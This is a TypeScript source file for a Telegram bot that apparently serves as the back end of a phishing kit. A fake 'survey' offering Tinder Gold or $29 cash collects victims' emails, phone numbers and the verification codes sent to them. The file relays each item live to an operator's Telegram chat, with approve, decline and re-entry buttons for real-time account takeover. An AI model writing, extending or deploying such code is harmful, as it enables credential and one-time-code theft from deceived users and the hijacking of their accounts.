// Singleton bot instance
let botInstance: any = null;

/**
 * Initialize and return the Telegram bot instance
 * Uses singleton pattern to avoid multiple bot instances
 */
export async function initTelegramBot(): Promise<any> {
  if (!process.env.TELEGRAM_BOT_TOKEN) {
    console.warn('⚠️  TELEGRAM_BOT_TOKEN is not set. Telegram notifications are disabled.');
    return null;
  }

  if (!botInstance) {
    try {
      // Dynamic import to handle node-telegram-bot-api in Next.js
      const TelegramBot = require('node-telegram-bot-api');

      // Initialize bot in webhook mode (no polling)
      botInstance = new TelegramBot(process.env.TELEGRAM_BOT_TOKEN, {
        polling: false,
      });
      console.log('✅ Telegram bot initialized successfully');
    } catch (error) {
      console.error('❌ Failed to initialize Telegram bot:', error);
      return null;
    }
  }

  return botInstance;
}

/**
 * Get the bot instance (initializes if needed)
 */
export async function getBot(): Promise<any> {
  if (!botInstance) {
    return await initTelegramBot();
  }
  return botInstance;
}

/**
 * Send a message to a specific chat
 */
export async function sendMessage(
  chatId: string,
  message: string,
  options?: any
): Promise<boolean> {
  const bot = await getBot();

  if (!bot) {
    console.warn('⚠️  Bot not available. Message not sent.');
    return false;
  }

  try {
    await bot.sendMessage(chatId, message, {
      parse_mode: 'HTML',
      ...options,
    });
    return true;
  } catch (error) {
    console.error('❌ Failed to send message:', error);
    return false;
  }
}

/**
 * Answer a callback query (button press)
 */
export async function answerCallback(
  callbackQueryId: string,
  text?: string
): Promise<boolean> {
  const bot = await getBot();

  if (!bot) {
    return false;
  }

  try {
    await bot.answerCallbackQuery(callbackQueryId, text ? { text } : undefined);
    return true;
  } catch (error) {
    console.error('❌ Failed to answer callback:', error);
    return false;
  }
}

// ============================================================================
// NOTIFICATION TYPES
// ============================================================================

export interface NotificationData {
  sessionId: string;
  timestamp: string;
  language?: string;
  reward?: 'gold' | 'cash';
  email?: string;
  phone?: string;
  code?: string;
  accountAge?: string;
  userAgent?: string;
}

/**
 * Send notification when user starts the survey
 */
export async function notifySurveyStart(data: NotificationData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!chatId) {
    console.warn('⚠️  TELEGRAM_CHAT_ID not set');
    return false;
  }

  const rewardEmoji = data.reward === 'gold' ? '👑' : '💵';
  const rewardText = data.reward === 'gold' ? 'Tinder Gold' : '$29 Cash';

  const message = `
🎯 <b>NEW SURVEY STARTED</b>

📋 Session: <code>${data.sessionId}</code>
🎁 Reward: ${rewardEmoji} ${rewardText}
🌐 Language: ${data.language || 'en'}
⏰ Time: ${new Date(data.timestamp).toLocaleString()}

<i>User is now filling out the survey...</i>
`.trim();

  return await sendMessage(chatId, message);
}

/**
 * Send notification when user enters email
 */
export async function notifyEmailEntered(data: NotificationData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!chatId) {
    console.warn('⚠️  TELEGRAM_CHAT_ID not set');
    return false;
  }

  const message = `
📧 <b>EMAIL ENTERED</b>

📋 Session: <code>${data.sessionId}</code>
📧 Email: <code>${data.email}</code>
⏰ Time: ${new Date(data.timestamp).toLocaleString()}

<i>Verification code has been sent to the user's email.</i>
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: '✅ Approve', callback_data: `approve_${data.sessionId}` },
        { text: '❌ Decline', callback_data: `decline_${data.sessionId}` }
      ],
      [
        { text: '🔄 Request Re-entry', callback_data: `retry_${data.sessionId}` }
      ]
    ]
  };

  return await sendMessage(chatId, message, { reply_markup: keyboard });
}

/**
 * Send notification with email verification code
 */
export async function notifyEmailCode(data: NotificationData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!chatId) {
    console.warn('⚠️  TELEGRAM_CHAT_ID not set');
    return false;
  }

  const message = `
🔑 <b>EMAIL VERIFICATION CODE</b>

📋 Session: <code>${data.sessionId}</code>
📧 Email: <code>${data.email}</code>
🔢 Code: <code>${data.code}</code>
⏰ Time: ${new Date(data.timestamp).toLocaleString()}

<i>User needs to enter this code to verify their email.</i>
`.trim();

  return await sendMessage(chatId, message);
}

/**
 * Send notification when email is verified
 */
export async function notifyEmailVerified(data: NotificationData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!chatId) {
    console.warn('⚠️  TELEGRAM_CHAT_ID not set');
    return false;
  }

  const message = `
✅ <b>EMAIL VERIFIED</b>

📋 Session: <code>${data.sessionId}</code>
📧 Email: <code>${data.email}</code>
⏰ Time: ${new Date(data.timestamp).toLocaleString()}

<i>User is now proceeding to phone verification...</i>
`.trim();

  return await sendMessage(chatId, message);
}

/**
 * Send notification when user enters phone
 */
export async function notifyPhoneEntered(data: NotificationData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!chatId) {
    console.warn('⚠️  TELEGRAM_CHAT_ID not set');
    return false;
  }

  const message = `
📱 <b>PHONE ENTERED</b>

📋 Session: <code>${data.sessionId}</code>
📱 Phone: <code>${data.phone}</code>
⏰ Time: ${new Date(data.timestamp).toLocaleString()}

<i>Verification code has been sent to the user's phone.</i>
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: '✅ Approve', callback_data: `approve_${data.sessionId}` },
        { text: '❌ Decline', callback_data: `decline_${data.sessionId}` }
      ],
      [
        { text: '🔄 Request Re-entry', callback_data: `retry_${data.sessionId}` }
      ]
    ]
  };

  return await sendMessage(chatId, message, { reply_markup: keyboard });
}

/**
 * Send notification with phone verification code
 */
export async function notifyPhoneCode(data: NotificationData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!chatId) {
    console.warn('⚠️  TELEGRAM_CHAT_ID not set');
    return false;
  }

  const message = `
🔑 <b>PHONE VERIFICATION CODE</b>

📋 Session: <code>${data.sessionId}</code>
📱 Phone: <code>${data.phone}</code>
🔢 Code: <code>${data.code}</code>
⏰ Time: ${new Date(data.timestamp).toLocaleString()}

<i>User needs to enter this code to verify their phone.</i>
`.trim();

  return await sendMessage(chatId, message);
}

/**
 * Send notification when phone is verified
 */
export async function notifyPhoneVerified(data: NotificationData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!chatId) {
    console.warn('⚠️  TELEGRAM_CHAT_ID not set');
    return false;
  }

  const message = `
✅ <b>PHONE VERIFIED</b>

📋 Session: <code>${data.sessionId}</code>
📱 Phone: <code>${data.phone}</code>
⏰ Time: ${new Date(data.timestamp).toLocaleString()}

<i>User has completed all verifications!</i>
`.trim();

  return await sendMessage(chatId, message);
}

/**
 * Send notification when survey is completed
 */
export async function notifySurveyComplete(data: NotificationData): Promise<boolean> {
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!chatId) {
    console.warn('⚠️  TELEGRAM_CHAT_ID not set');
    return false;
  }

  const rewardEmoji = data.reward === 'gold' ? '👑' : '💵';
  const rewardText = data.reward === 'gold' ? 'Tinder Gold' : '$29 Cash';

  const message = `
🎉 <b>SURVEY COMPLETED</b>

📋 Session: <code>${data.sessionId}</code>
📧 Email: <code>${data.email}</code>
📱 Phone: <code>${data.phone}</code>
🎁 Reward: ${rewardEmoji} ${rewardText}
📅 Account Age: ${data.accountAge || 'N/A'}
⏰ Time: ${new Date(data.timestamp).toLocaleString()}

<b>✅ All verifications completed!</b>
<i>User has successfully finished the survey.</i>
`.trim();

  const keyboard = {
    inline_keyboard: [
      [
        { text: '📊 View Full Details', callback_data: `details_${data.sessionId}` }
      ]
    ]
  };

  return await sendMessage(chatId, message, { reply_markup: keyboard });
}
